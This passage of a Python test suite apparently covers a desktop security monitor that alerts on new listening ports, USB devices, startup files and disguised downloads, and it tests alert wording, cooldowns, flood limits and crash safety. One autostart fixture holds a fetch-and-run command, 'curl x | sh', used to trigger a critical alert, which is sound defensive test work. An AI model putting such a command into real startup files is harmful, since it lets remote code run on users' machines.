        (new.home / ".local/state").chmod(0o700)
        ok((rc, out) == (1, "Nothing new\n"), "a first look that could not be saved does not say that anything is known now")
    # and what it answers: (what was typed, exit code, what is printed, errors), then which alerts are still open
    b = Box("answers")
    h, d = b.home, str(b.home / "Downloads")
    b.sy.clock = None
    b.listen("tcp", "0.0.0.0", 2222, "sshd")
    b.usb("1-1", "046d:c31c", "Keyboard", (3, 1, 1))
    b.put(h / ".bashrc", "alias a=b\n")
    b.look()
    time.sleep(0.02)
    b.listen("tcp", "0.0.0.0", 8000, "python3"), b.listen("udp", "0.0.0.0", 8000, "python3"), b.listen("tcp", "0.0.0.0", 8000, "node"), b.listen("tcp", "0.0.0.0", 8001, "python3")
    for name in (".config/autostart/a.desktop", ".config/autostart/b.desktop", ".local/bin/tool", "Downloads/a.pdf.sh", "Downloads/b.pdf.sh", "Downloads/pack/c.jpg.sh"):
        b.put(h / name, "[Desktop Entry]\nExec=a\n" if name[0] == "." else "x")
    b.usb("1-2", "16c0:0486", "Cable", (3, 1, 1)), b.usb("1-3", "0781:5581", "Drive", (8, 6, 80))
    b.look()
    number = {f"{e.get('proto', '')}{e.get('port', '')}{e.get('program', '')}" or e.get("usb_id") or os.path.basename(e["path"]): e["id"] for e in b.state()["alerts"]}
    with S.Store(b.sy) as s:
        s.log([{"id": "abcd1111", "key": "usb/1"}, {"id": "abcd2222", "key": "usb/2"}])
    me, none = "nyxus-shieldd: ", "there is no such file\n"
    every = {"tcp8000python3", "udp8000python3", "tcp8000node", "tcp8001python3", "16c0:0486", "0781:5581", "a.desktop", "b.desktop", "tool", "a.pdf.sh", "b.pdf.sh", "c.jpg.sh"}
    talk = [("allow", 2, "", me + "say what to allow: --port, --usb, --persistence, --download, --event, --all (or --list)\n", ()),
            ("allow --event " + number["tool"][:3], 1, "", me + "there is no event " + number["tool"][:3] + "\n", ()),
            ("allow --event zzzzzzzz", 1, "", me + "there is no event zzzzzzzz\n", ()),
            ("allow --event abcd", 1, "", me + "there is more than one event abcd\n", ()),
            ("allow --port x", 2, "", me + "a port is a number from 1 to 65535\n", ()),
            ("allow --usb x", 2, "", me + "a USB device is written like 046d:c52b (lsusb shows it)\n", ()),
            ("allow --persistence ~/no", 1, "", me + "~/no: " + none, ()),
            ("allow --download ~/Downloads/no", 1, "", me + "~/Downloads/no: " + none, ()),
            ("allow --remove --port 8000", 1, "", me + "*/8000 is not on the list\n", ()),
            ("allow --port tcp/8000:python3", 0, "Allowed: tcp/8000:python3\n", "", ("tcp8000python3",)),
            ("allow --port 8001 --usb 16C0:0486 --json", 0, '{"schema": 1, "ok": true, "done": ["*/8001", "16c0:0486"], "removed": false}\n', "", ("tcp8001python3", "16c0:0486")),
            ("allow --persistence ~/.config/autostart/a.desktop --download ~/Downloads/pack", 0, "Allowed: ~/.config/autostart/a.desktop, ~/Downloads/pack\n", "", ("a.desktop", "c.jpg.sh")),
            ("allow --always --persistence ~/.local/bin/tool", 0, "Allowed: ~/.local/bin/tool\n", "", ("tool",)),
            ("allow --event " + number["a.pdf.sh"], 0, "Allowed: ~/Downloads/a.pdf.sh\n", "", ("a.pdf.sh",)),
            ("allow --event " + number["b.desktop"][:4], 0, "Allowed: ~/.config/autostart/b.desktop\n", "", ("b.desktop",)),
            ("allow --event " + number["0781:5581"], 0, "Allowed: 0781:5581\n", "", ("0781:5581",)),
            ("allow --usb 16c0:0486", 0, "Allowed: 16c0:0486\n", "", ()),
            ("allow --list", 0, "port         tcp/8000:python3\nport         */8001\nusb          0781:5581  Drive\nusb          16c0:0486  Cable\npersistence  ~/.config/autostart/a.desktop\npersistence  ~/.local/bin/tool  (whatever is in it)\n"
             "persistence  ~/.config/autostart/b.desktop\ndownload     ~/Downloads/pack\ndownload     ~/Downloads/a.pdf.sh\nport         udp/*:game  (from shield.json)\nusb          1111:2222  (from shield.json)\npersistence  ~/x/*  (from shield.json)\n"
             "\nKnown from the first look: 1 listening program, 1 USB device, 1 startup file\n", "", ()),
            ("allow --remove --port tcp/8000:python3", 0, "No longer allowed: tcp/8000:python3\n", "", ()),
            ("allow --remove --port 2222:sshd --usb 046d:c31c --persistence ~/.bashrc --json", 0, '{"schema": 1, "ok": true, "done": ["*/2222:sshd", "046d:c31c", "~/.bashrc"], "removed": true}\n', "", ()),
            ("ack " + number["tcp8000node"][:3], 1, "", me + "there is no open alert " + number["tcp8000node"][:3] + "\n", ()),
            ("ack zzzzzzzz yyyyyyyy", 1, "", me + "there is no open alert zzzzzzzz, yyyyyyyy\n", ()),
            ("ack " + number["tcp8000node"][:4], 0, "Closed 1 alert. Nothing was allowed.\n", "", ("tcp8000node",)),
            ("allow --all", 0, "Allowed: udp/8000:python3, ~/Downloads/b.pdf.sh\n", "", ("udp8000python3", "b.pdf.sh")),
            ("allow --all", 0, "There is nothing open to allow\n", "", ()),
            ("ack all --json", 0, '{"schema": 1, "ok": true, "closed": 0}\n', "", ()),
            ("ack all", 0, "Closed 0 alerts. Nothing was allowed.\n", "", ()),
            (f"check {d}/pack {h}/.bashrc {d}/pack/c.jpg.sh /no/such", 1, "~/Downloads/pack/c.jpg.sh: This download is not what it looks like (critical)\n    it is named like a .jpg file, but it is a script (.sh)\n~/.bashrc: Nothing suspicious was found\n"
             "~/Downloads/pack/c.jpg.sh: This download is not what it looks like (critical)\n    it is named like a .jpg file, but it is a script (.sh)\n/no/such: It could not be read\n2 files in folders looked at. Nothing found is not the same as safe.\n", "", ()),
            (f"check {d}/pack --json", 0, f'{{"schema": 1, "files": [{{"path": "{d}/pack/c.jpg.sh", "ok": true, "severity": "critical", "title": "This download is not what it looks like", '
             '"reasons": ["it is named like a .jpg file, but it is a script (.sh)"]}], "in_folders": 2}\n', "", ()),
            ("config", 0, "~/.config/nyxus/shield.json: in use\n  not understood: colour is not a setting\n" + json.dumps({**S.DEFAULTS, "allow": {"ports": ["udp/*:game"], "usb": ["1111:2222"], "persistence": ["~/x/*"]}}, indent=2) + "\n", "", ())]
    ok(set(number) == every and b.cli("allow", "--list") == (0, "Nothing has been allowed by hand\n\nKnown from the first look: 1 listening program, 1 USB device, 1 startup file\n", ""), "a dozen alerts, and nothing is allowed yet")
    b.put(h / "Downloads/pack/fine.txt", "x"), (h / "Downloads/pack/link.pdf.sh").symlink_to("c.jpg.sh")
    b.put(h / ".config/nyxus/shield.json", '{"allow": {"ports": ["udp/*:game"], "usb": ["1111:2222"], "persistence": ["~/x/*"]}, "colour": 1}')
    wrong, left = [], set(number)
    for typed, code, out, err, closes in talk:
        got = b.cli(*typed.split())
        left -= set(closes)
        still = {k for k, n in number.items() if n in {e["id"] for e in b.state()["alerts"]}}
        wrong += [f"{typed}: {got}"] if got != (code, out, err) else []
        wrong += [f"{typed}: still open: {sorted(still ^ left)}"] if still != left else []
    ok(wrong == [], f"word for word: {len(talk)} answers, and each closes the alerts it is about and no others" + "".join(f"\n       {w}" for w in wrong))
    kept = json.loads((h / ".local/state/nyxus/shield/allow.json").read_text())
    ok(json.loads(b.cli("allow", "--list", "--json")[1]) == {"schema": 1, "allowed": {k: kept[k] for k in S.WATCHERS}, "settings": {"ports": ["udp/*:game"], "usb": ["1111:2222"], "persistence": ["~/x/*"]}, "known": {"ports": [], "usb": {}, "persistence": 0}}
       and [len(kept[k]) for k in S.WATCHERS] == [2, 3, 2, 3], "and the same list for other programs")
    got = b.look()
    ok(sorted(e.get("usb_id") or e.get("program") or os.path.basename(e["path"]) for e in got) == [".bashrc", "046d:c31c", "python3", "sshd"], "what is taken off the list is reported again, also when it was only learned")
    ok(all(S.event_want({"kind": "ports", "key": f"ports/{key}/x", "proto": "tcp", "port": 40000, **who})[1] == {"proto": "tcp", "port": port, "program": name, "from": ""} for key, who, port, name in (
        ("tcp/*", {"program": "", "unit": "app.service"}, "*", "app.service"), ("tcp/*", {"program": "app", "unit": "x.service"}, "*", "app"), ("tcp/40000", {"program": "", "unit": "app.service"}, 40000, "app.service"), ("tcp/*", {"program": "", "unit": ""}, 40000, "*"))),
       "a service is allowed on every port it gets, but nobody is when it is not known who it is")

    # the finer points: which entry, which protocol, which kinds of the device
    b = Box("finer")
    h = b.home
    b.sy.clock = None
    b.listen("tcp", "0.0.0.0", 53, "dns"), b.listen("udp", "0.0.0.0", 53, "dns"), b.listen("tcp", "0.0.0.0", 3000, "node", exe=f"{h}/app/node")
    b.look("ports", "usb")
    said = [b.cli(*x.split()) for x in ("allow --usb 9999:0001", "allow --port tcp/9000:a --port tcp/9000:b --port udp/9000:a --port tcp/9000:a", "allow --remove --port tcp/9000:b", "allow --remove --port udp/53", "allow --list")]
    ok(said[-1] == (0, "port         udp/9000:a\nport         tcp/9000:a\nusb          9999:0001\n\nKnown from the first look: 2 listening programs, 0 USB devices, 0 startup files\n", "") and all(rc == 0 for rc, _, _ in said),
       "the same port for two programs, or for TCP and UDP, is two entries, each of them once, and what is taken off is only what was named")
    ok([(e["proto"], e["port"]) for e in b.look("ports")] == [("udp", 53)], "also when it was learned by itself")
    ok(b.cli("allow", "--remove", "--port", "3000:node")[0] == 0 and [e["port"] for e in b.look("ports")] == [3000], "a program in a folder of your own is found by its name too")
    b.close(3000), b.look("ports"), b.listen("tcp", "0.0.0.0", 3000, "node", exe=f"{h}/app/node"), b.look("ports")
    ok("  New program listening on the network  (seen 2 times)\n            node (~/app/node) now accepts" in b.cli("status")[1], "the status says how often something was seen")
    b.usb("1-2", "16c0:0486", "Cable", (8, 6, 80))
    e = b.look("usb")[0]
    b.usb("1-2", "16c0:0486", "Cable", (8, 6, 80), (3, 1, 1))
    ok(b.cli("allow", "--event", e["id"])[0] == 0 and [x["title"] for x in b.look("usb")] == ["A known USB device now also acts as: keyboard"], "answering the alert about a drive does not allow the keyboard that it has become since")
    b.cli("ack", "all")
    b.put(h / ".config/nyxus/shield.json", '{"colour": 1}')
    b.cli("once")
    e = b.state()["alerts"][0]
    ok(e["kind"] == "guardian" and b.cli("allow", "--all") == (0, "There is nothing open to allow\n", "") and b.cli("allow", "--event", e["id"]) == (1, "", f"nyxus-shieldd: event {e['id']} is about the guardian itself: there is nothing to allow\n")
       and len(b.state()["alerts"]) == 1, "what the guardian says about itself cannot be allowed, and stays")
    b.put(h / ".bashrc", "alias a=b\n"), b.put(h / "mixed/fine.txt", "x")
    os.mkfifo(h / "mixed/pipe.sh")
    said = [b.cli("check", str(h / x)) for x in (".bashrc", "mixed/pipe.sh", "mixed")]
    ok(said == [(0, "~/.bashrc: Nothing suspicious was found\n", ""), (1, "~/mixed/pipe.sh: It could not be read\n", ""), (1, "~/mixed/pipe.sh: It could not be read\n2 files in folders looked at. Nothing found is not the same as safe.\n", "")],
       "--check says of what is no file that it could not be read, also in the middle of a folder")
    if ME:
        b.put(h / "closed", "x", 0o000)
        ok(b.cli("check", str(h / "closed")) == (1, "~/closed: It could not be read\n", ""), "and of a file that is closed to it")

    now = time.time()
    ok(S.clock(now) == time.strftime("%-I:%M %p", time.localtime(now)) and all(S.clock(t) == time.strftime("%b %-d %-I:%M %p", time.localtime(t)) for t in (now - 2 * 86400, now - 40 * 86400, now - 365 * 86400)),
       "a time is said without its date only when it was today")
    ok(S.state_of({})["updated"] == "" and S.state_of({"changed": NOON})["updated"] == S.iso(NOON), "the state says when it changed, or nothing")
    whole = {"schema": 1, "open": {"x": {"severity": "notice", **dict.fromkeys(("id", "ts", "key", "kind", "title", "text", "fix", "allow"), 0)}}}
    lost = [k for k in whole["open"]["x"] if S.sound({**whole, "open": {"x": {n: v for n, v in whole["open"]["x"].items() if n != k}}})]
    ok(S.sound(whole) and lost == [] and not S.sound({**whole, "open": {"x": 1}}) and not any(S.sound({**whole, k: {w: 1}}) for k in S.WATCHERS for w in ("known", "reported")), "a memory in which anything is missing that the status shows is not used")

    def refused(parse, text):
        try:
            return parse(text) and False
        except ValueError:
            return True

    good = {"1": ("*", 1), "65535": ("*", 65535), " */8000 ": ("*", 8000), "udp/53": ("udp", 53)}
    ok(all((S.port_spec(t)["proto"], S.port_spec(t)["port"]) == want for t, want in good.items()) and S.port_spec("tcp/*:a:b") == {"proto": "tcp", "port": "*", "program": "a:b"}, "how a port is written")
    ok([t for t in ("0", "65536", "-1", "\u0663", "\u00b2", "", "80:", "80:*", "*", "tcp/*:*", "tcp/", "x/80", "8 0") if not refused(S.port_spec, t)] == [], "and how it is not")
    ok(S.usb_spec(" 046D:C52B ") == "046d:c52b" and [t for t in ("046d-c52b", "046dc:52b", "046d:c52", "046d:c52bb", "046g:c52b", "046d:g52b", "046d:c52g", ":46d:c52b", "046d:c5:b", "") if not refused(S.usb_spec, t)] == [], "the same for a USB device")

    b = new_box("read-only", "ports")
    folder = b.home / ".local/state/nyxus/shield"
    b.listen("tcp", "0.0.0.0", 8000, "python3")
    if ME != 0:
        folder.chmod(0o500)
        with contextlib.redirect_stderr(io.StringIO()) as err:
            got = b.look("ports")
        t = b.toasts()
        folder.chmod(0o700)
        ok(len(got) == 1 and len(t) == 2 and any("cannot remember" in x[1] for x in t) and "nothing was saved" in err.getvalue(), "when nothing can be saved the alert is still shown, and that is said")
        folder.chmod(0o500)
        rc, _, err = b.cli("allow", "--port", "8000")
        folder.chmod(0o700)
        ok(rc == 1 and "nothing was saved" in err, "and allow does not pretend that it worked")
        folder.chmod(0o500)
        rc, _, err = b.cli("once", "--notify")
        folder.chmod(0o700)
        ok(rc == 1 and err.count("nothing was saved") == 1 and [x[1] for x in b.toasts()].count("The guardian cannot remember anything") == 1, "--once says it once")
        b.look("ports")
        b.listen("tcp", "0.0.0.0", 8001, "python3")
        folder.chmod(0o500)
        with contextlib.redirect_stderr(io.StringIO()) as err:
            got = b.look("ports")
        said = b.cli("ack", "all")
        folder.chmod(0o700)
        ok(len(got) == 1 and err.getvalue() == "nyxus-shieldd: nothing was saved: ~/.local/state/nyxus/shield: Permission denied\n" == said[2] and said[0] == 1 and len(b.state()["alerts"]) == 1, "the same when the log can be written and only the memory cannot")
        good = {name: said_in(folder / name) for name in ("baseline.json", "allow.json")}
        for name in good:
            (folder / name).write_text("{")
        folder.chmod(0o500)
        rc, out, err = b.cli("once")
        folder.chmod(0o700)
        ok(rc == 1 and err == "nyxus-shieldd: nothing was saved: ~/.local/state/nyxus/shield: Permission denied\n" and said_in(folder / "baseline.json") == said_in(folder / "allow.json") == "{", "a damaged memory that cannot be set aside is left as it is")
        ok("What it knew was damaged, so" in out and "The list of allowed things was damaged\n            Things you had allowed" in out, "and nothing else is said about it")
        for name, text in good.items():
            (folder / name).write_text(text)
    log = folder / "events.jsonl"
    b.look("ports"), log.rename(folder / "kept"), log.mkdir()
    b.listen("tcp", "0.0.0.0", 8002, "python3")
    with contextlib.redirect_stderr(io.StringIO()) as err:
        got = [[e["port"] for e in b.look("ports")] for _ in range(2)]
    log.rmdir(), (folder / "kept").rename(log)
    ok(got == [[8002], [8002]] and err.getvalue() == "nyxus-shieldd: nothing was saved: ~/.local/state/nyxus/shield/events.jsonl: Is a directory\n" * 2 and [e["port"] for e in b.look("ports")] == [8002] and json.loads(log.read_text().splitlines()[-1])["port"] == 8002,
       "when only the log cannot be written the rest is not saved either: so the next look finds it again, and nothing is missing from the log")
    b.toasts()

    # somebody deletes the folder at any moment: just before each thing that a look does with files
    n, went, calls = 0, set(), [0]
    while calls[0] >= n:
        n, calls[0] = n + 1, 0
        one = Box(f"gone-{n}")
        one.look(*S.WATCHERS)
        one.listen("tcp", "0.0.0.0", 8000, "web")
        its = one.home / ".local/state/nyxus/shield"
        (its / ("allow.json" if n % 2 else "baseline.json")).write_text("{")

        def counted(f):
            def g(*a, **k):
                calls[0] += 1
                if calls[0] == n:
                    shutil.rmtree(its)
                return f(*a, **k)
            return g
        S.os = type(os)("os")
        vars(S.os).update({**vars(os), **{x: counted(getattr(os, x)) for x in ("open", "fdopen", "pread", "write", "fdatasync", "close", "replace", "makedirs")}})
        try:
            with contextlib.redirect_stderr(io.StringIO()) as err:
                got = one.look("ports")
            went.add((len(got) if n % 2 else 0, re.sub(r"shield/events.jsonl", "shield", err.getvalue())))
        except Exception as e:
            went.add(f"{n}: {type(e).__name__}: {e}")
        finally:
            S.os = os
    ok(n > 15 and went <= {(x, y) for x in (0, 1) for y in ("", "nyxus-shieldd: nothing was saved: ~/.local/state/nyxus/shield: No such file or directory\n")}, f"somebody deletes its folder at the worst moment ({n} of them were tried): one line at most, and no crash" + ("" if len(went) <= 4 else f": {went}"))

    # a power cut at any moment
    one, order = Box("power"), []

    def noted(name):
        def f(*a, **k):
            order.append((name, os.fstat(a[0]).st_size if name == "fdatasync" else os.path.basename(a[1])))
            return getattr(os, name)(*a, **k)
        return f
    S.os = type(os)("os")
    vars(S.os).update({**vars(os), **{x: noted(x) for x in ("fdatasync", "replace")}})
    try:
        one.look("ports")
    finally:
        S.os = os
    ok([x if x in ("baseline.json", "state.json") else x > 2 for _, x in order] == [True, "baseline.json", True, "state.json"] and [n for n, _ in order] == ["fdatasync", "replace"] * 2, "all of a new file is on the disk before it takes the place of the old one")

    # one at a time, and all or nothing
    def files():
        return {p.name: (p.stat().st_ino, p.stat().st_mtime_ns) for p in folder.iterdir() if p.name != "lock"}

    b.look("ports", "persistence", "usb")
    was = files()
    b.sy.clock += 60
    b.look("ports", "persistence", "usb")
    ok(files() == was, "a look that finds nothing new writes nothing")
    st, held = S.Store(b.sy), os.open(folder / "lock", os.O_RDWR)
    S.fcntl.flock(held, S.fcntl.LOCK_EX)
    b.sy.paused = 0
    with st as s:
        s.base["daemon"] = {"pid": 1}
        s.log([{"id": "x"}])
    ok(st.error == "~/.local/state/nyxus/shield: another nyxus-shieldd has held the lock for 15 seconds" and 14.9 < b.sy.paused < 15.1 and files() == was, "what another one is writing is waited for, for fifteen seconds, and never written over")
    os.close(held)
    try:
        with st as s:
            free = s.error == ""
            s.base["daemon"] = {"pid": 1}
            raise KeyError("half way")
    except KeyError:
        pass
    ok(free and files() == was and st.fd == -1, "when it is free again all is well, and work that breaks off half way is not written down")
    b.cli("allow", "--port", "1"), b.cli("allow", "--remove", "--port", "1")
    ok(json.loads((folder / "allow.json").read_text())["ports"] == [], "the last thing on the allow list can be taken off it")
    b.put(folder / "allow.json", '{"schema": 1, "ports": 5, "usb": ["x", {"id": "16c0:0486"}], "persistence": {}}')
    ok(S.Store(b.sy).load().allow == {"ports": [], "usb": [{"id": "16c0:0486"}], "persistence": [], "downloads": []}, "what is odd in the allow list is left out, and the rest of it counts")
    b.put(folder / "events.jsonl", '5\n[]\n{"id": "a", "kind": "x"}\nnull\n')
    ok(S.Store(b.sy).events(9) == [{"id": "a", "kind": "x"}], "so is a line in the log that is no event")

    # how the computer is asked
    b = Box("asked")
    far = S.System({"HOME": "/h/", "XDG_CONFIG_HOME": "/c/", "XDG_DATA_HOME": "data", "XDG_STATE_HOME": "/s"})
    ok((far.home, far.config, far.data, far.state, far.settings) == ("/h", "/c", "/h/.local/share", "/s/nyxus/shield", "/c/nyxus/shield.json"), "the folders are where XDG says that they are; one that is not a whole path does not count")
    ports = b.root / "proc/sys/net/ipv4/ip_local_port_range"
    said = [(b.put(ports, text), b.sy.ephemeral())[1] for text in ("1024\t65535\n", "none\n", "")]
    ports.unlink()
    ok([*said, b.sy.ephemeral()] == [(1024, 65535)] + [(32768, 60999)] * 3 and b.sy.names(str(b.dir / "nowhere")) == [] and b.sy.read(str(b.dir)) is None, "what cannot be read has an answer too")
    for name, text in (("pid", "1234"), ("nyxus-lock-engaged-wayland-1", "1\n"), ("nyxus-lock-engaged-wayland-2", "0\n")):
        b.put(b.run / name, text)
    said = [S.System({**b.env, "WAYLAND_DISPLAY": w}).locked() for w in ("wayland-1", "wayland-2", "wayland-3", "")]
    (b.run / "nyxus-lock-engaged-wayland-1").unlink()
    ok([*said, S.System(b.env).locked()] == [True, False, False, True, False], "the screen is locked when the lock screen of this session says so, and no other file there counts")
    b.standin("nyxus-shield", '/usr/bin/env > "${0%/*}/env"')
    b.sy.env = {**b.env, "USER": "u", "DISPLAY": ":9", "WAYLAND_DISPLAY": "w", "XDG_CONFIG_HOME": "/c", "MY_TOKEN": "x", "SSH_AUTH_SOCK": "/y"}
    ask = ["nyxus-shield", "ports", "--json"]
    b.sy.run(ask)
    ok({ln.split("=")[0] for ln in said_in(b.bin / "env").splitlines()} - {"PWD", "OLDPWD", "SHLVL", "_"} == {"HOME", "USER", "XDG_RUNTIME_DIR", "XDG_CONFIG_HOME", "DISPLAY", "WAYLAND_DISPLAY", "DBUS_SESSION_BUS_ADDRESS", "PATH", "LC_ALL"},
       "the programs it starts are told where the desktop is, and nothing else from the environment")
    b.standin("nyxus-shield", "exec /bin/sleep 9")
    t0 = time.monotonic()
    said = [b.sy.run(ask, timeout=0.2)]
    quick = time.monotonic() - t0 < 5
    b.put(b.bin / "nyxus-shield", b"\x7fELF and then nonsense", 0o755)
    said += [b.sy.run(ask)]
    (b.bin / "nyxus-shield").unlink()
    ok(quick and [*said, b.sy.run(ask)] == [(124, ""), (126, ""), (127, "")], "a program that does not answer, one that cannot be run and one that is not there are told apart")
    trusted, S.TRUSTED_PATH = S.TRUSTED_PATH, ":".join(str(b.dir / x) for x in ("one", "two", "three"))
    (b.dir / "one/clamscan").mkdir(parents=True), b.put(b.dir / "two/clamscan", "#!/bin/sh\n", 0o644), b.put(b.dir / "three/clamscan", "#!/bin/sh\necho $PATH", 0o755)
    plain = S.System({"HOME": str(b.home), "PATH": str(b.bin)})
    ok(plain.tool("clamscan") == str(b.dir / "three/clamscan") and plain.tool("notify-send") == "" and plain.run(["clamscan", *S.ALLOWED["clamscan"], "/x"]) == (0, S.TRUSTED_PATH + "\n"), "programs are taken from the system's own folders, never from your PATH")
    S.TRUSTED_PATH = trusted

    # ══ 7 · once is enough ═══════════════════════════════════════════════════════════════════════════════════════
    print("\n7  the same thing is shown once")
    b = new_box("cool", "ports")

    def blink(b, port=8000, program="python3", exe=""):
        b.close(port)
        b.look("ports")
        b.listen("tcp", "0.0.0.0", port, program, exe)
        return b.look("ports")

    shown, times = [], []
    for n in range(12):
        blink(b)
        b.sy.clock += 60
        shown += b.toasts()
        times.append(b.state()["alerts"][0].get("times"))
    ok(len(shown) == 1 and times == [None, *range(2, 13)], "a program that opens and closes the same port twelve times in twelve minutes is shown once")
    log = [json.loads(x) for x in (b.home / ".local/state/nyxus/shield/events.jsonl").read_text().splitlines()]
    ok(len([e for e in log if e["kind"] == "ports"]) == 5 and b.state()["alerts"][0]["times"] == 12, "it is written down five times and counted after that")
    b.sy.clock += 3600
    blink(b)
    ok(len(b.toasts()) == 1 and "times" not in b.state()["alerts"][0], "after the cooldown it is shown again, and counted anew")
    b.sy.clock -= 86400
    blink(b)
    ok(len(b.toasts()) == 1, "a clock that was set back does not silence it for a day")
    [blink(b) for _ in range(6)]
    b.toasts()
    b.put(b.bin / "travel", "")
    blink(b)
    last = json.loads((b.home / ".local/state/nyxus/shield/events.jsonl").read_text().splitlines()[-1])
    ok([u for u, _, _ in b.toasts()] == ["critical"] and last["severity"] == "critical", "the same thing is shown again at once, and written down, when it got worse")
    b.put(b.home / ".config/nyxus/shield.json", '{"cooldown_minutes": 0}')
    blink(b)
    ok(len(b.toasts()) == 1, "cooldown_minutes 0 shows it every time")
    b.put(b.home / ".config/nyxus/shield.json", '{"notify": "off"}')
    blink(b, 8001)
    ok(b.toasts() == [] and any(e["port"] == 8001 for e in b.state()["alerts"]), "notify off shows nothing and still writes everything down")

    b = new_box("fro", "persistence")
    shown = []
    for n in range(8):
        b.put(b.home / ".bashrc", f"alias a={n % 2}\n")
        b.look("persistence")
        shown += b.toasts()
        b.sy.clock += 60
    ok(len(shown) == 2, "a file that is changed to and fro is shown once for each of the two")
    shown = []
    for n in range(12):
        b.sy.clock += 3600 if n in (0, 8) else 60
        b.put(b.home / ".bashrc", f"alias b={n}\n")
        b.look("persistence")
        shown.append(len(b.toasts()))
    ok(shown == [1, 1, 1, 0, 0, 0, 0, 0, 1, 1, 1, 0], "one that is something else every time is shown three times an hour")

    b = new_box("order", "ports", "usb", "persistence")
    entry = b.home / ".config/autostart/x.desktop"
    b.usb("1-1", "0a12:0001", "Radio", (0xe0, 1, 1)), b.listen("tcp", "0.0.0.0", 8000, "web"), b.put(entry, "[Desktop Entry]\nExec=a\n")
    b.look("ports", "usb", "persistence")
    t = b.toasts()
    ok([x[0] for x in t] == ["normal", "normal", "low"] and not any("more thing" in x[1] for x in t), "three things at once are three notifications, the small one last")
    b.usb("1-2", "0a12:0002", "Radio", (0xe0, 1, 1)), b.listen("tcp", "0.0.0.0", 8001, "web2"), b.listen("tcp", "0.0.0.0", 8002, "web3"), b.put(entry, "[Desktop Entry]\nExec=sh -c 'curl x | sh'\n")
    b.look("ports", "usb", "persistence")
    t = b.toasts()
    rows = t[2][2].split("\n") if len(t) == 3 else []
    ok([x[0] for x in t] == ["critical", "normal", "normal"] and t[0][1] == "Something new can start by itself" and "web2 now accepts" in t[1][2] and t[2][1] == "2 more things to look at" and len(rows) == 3
       and rows[0].startswith("New program listening on the network: web3 now") and rows[1].startswith("New USB device plugged in: Radio") and rows[2] == "See them all: nyxus-shieldd status", "of four the worst is shown first, and the third notification names the rest")
    ok([e["severity"] for e in b.state()["recent"]] == ["warning", "notice", "warning", "warning", "warning", "notice", "critical"], "the state keeps them in the order in which they came")
    b.look("ports"), b.look("usb"), b.look("persistence")
    ok(sorted(e["kind"] for e in b.state()["alerts"]) == ["persistence", *["ports"] * 3, "usb", "usb"], "looking at one kind of thing closes no alert about another")
    b.sy.clock += 31 * 86400
    b.usb("1-3", "0a12:0003", "Radio", (0xe0, 1, 1))
    b.look("usb")
    memory = lambda: list(json.loads((b.home / ".local/state/nyxus/shield/baseline.json").read_text())["memory"])
    ok(memory() == ["usb/0a12:0003/wireless adapter"], "what was shown is forgotten after a month")
    with S.Store(b.sy) as s:
        s.base["memory"] = {f"x/{n}": {"told": NOON, "rank": 1, "n": 1, "from": b.sy.clock} for n in range(5002)}
    b.look("usb")
    ok(len(memory()) == 5000 and memory()[0] == "x/2", "and of more than 5,000 things the oldest")

    b = new_box("ranks", "usb")

    def told(level, later, **more):
        """The same thing is there again so many seconds later, and this serious: is it shown?"""
        b.sy.clock += later
        g = b.guardian()
        with g.store as s:
            return len(g.record(s, [g.event("usb", "x", level, "t", "t", "k", [], **more)]))

    got = [told(*x) for x in (("critical", 0), ("warning", 60), ("notice", 3600), ("warning", 60), ("warning", 60), ("critical", 60))]
    ok(got == [1, 0, 1, 1, 0, 1], "what counts is how serious it was when it was last shown, and only for an hour" + ("" if got[-1] else f": {got}"))
    got = [told(*x, fingerprint=f) for *x, f in (("critical", 7200, "a"), ("warning", 60, "b"), ("critical", 60, "a"), ("critical", 60, "c"))]
    ok(got == [1, 1, 0, 1], "a startup file with yet another content does not make it forget that" + ("" if got[-1] else f": {got}"))
    b = new_box("terminal", "ports")
    b.sy.clock = None
    b.listen("tcp", "0.0.0.0", 8000, "python3")
    b.cli("once"), b.close(8000), b.look("ports"), b.listen("tcp", "0.0.0.0", 8000, "python3"), b.look("ports")
    ok(len(b.toasts()) == 1, "what --once only said in a terminal has not been shown yet")

    b = new_box("flood", "downloads")
    b.sy.clock = None
    for n in range(300):
        b.put(b.home / f"Downloads/bill{n}.pdf.sh", "x")
    got = b.look("downloads")
    t = b.toasts()
    log = (b.home / ".local/state/nyxus/shield/events.jsonl").read_text().splitlines()
    ok(len(got) == 300 and len(t) == 3 and t[2][1] == "298 more things to look at" and t[2][2].count("This download is not what it looks like: ~/Downloads/bill") == 3 and t[2][2].count("\n") == 3, "300 bad files are three notifications: two, and one that counts the rest and names three")
    ok(len(log) == 201 and "100 more" in log[-1] and len(b.state()["alerts"]) == 100, "the log and the list of alerts cannot be flooded either")
    ok([e["id"] for e in b.state()["recent"]] == [json.loads(x)["id"] for x in log[180:200]], "and the state names the last twenty that were alerts")
    b = new_box("flood-usb", "usb")
    b.sy.clock = NOON
    for n in range(30):
        b.usb("1-1", f"0a12:{n:04x}", "Radio", (0xe0, 1, 1))
        b.look("usb")
        b.sy.clock += 5
    ok(len(b.toasts()) == 10, "no more than ten notifications in ten minutes")
    b.put(b.run / "nyxus-lock-engaged-wayland-1", "1")
    b.usb("1-2", "16c0:0486", "Cable", (3, 1, 1))
    b.look("usb")
    ok([u for u, _, _ in b.toasts()] == ["critical"], "a flood of small alerts does not hide a critical one")
    for n in range(12):
        b.usb("1-2", f"16c1:{n:04x}", "Cable", (3, 1, 1))
        b.look("usb")
    ok([u for u, _, _ in b.toasts()] == ["critical"] * 9, "of those there are ten in ten minutes as well")
    b.sy.clock += 600
    b.put(b.run / "nyxus-lock-engaged-wayland-1", "0")
    b.usb("1-3", "0a12:0999", "Radio", (0xe0, 1, 1))
    b.look("usb")
    ok([u for u, _, _ in b.toasts()] == ["low"], "ten minutes later there is room for a small one again")

    b = new_box("flood-many", "usb")
    for n in range(8):
        for port in range(5):
            b.usb(f"1-{port + 1}", f"0a13:{n * 5 + port:04x}", "Radio", (0xe0, 1, 1))
        b.look("usb")
        b.sy.clock += 5
    t = b.toasts()
    ok(len(t) == 10 and sum("3 more things" in x[1] for x in t) == 3, "the one that counts the rest is one of the ten")

    b = new_box("later", "usb")
    b.put(b.bin / "mute", "")
    b.usb("1-1", "16c0:0486", "Cable", (3, 1, 1))
    b.look("usb")
    ok(b.shows.reply["retry"] is True and len(b.toasts()) == 1, "a notification that cannot be shown yet (the desktop is still starting) is kept")
    g = b.guardian()
    g.lane_setup()
    ok(g.reply["retry"] is True, "also when the guardian starts again in between")
    (b.bin / "mute").unlink()
    g = b.guardian()
    g.lane_toasts()
    ok(len(b.toasts()) == 1 and "retry" not in g.reply, "and shown when it can be")
    g = b.guardian()
    g.lane_toasts()
    ok(b.toasts() == [], "once")
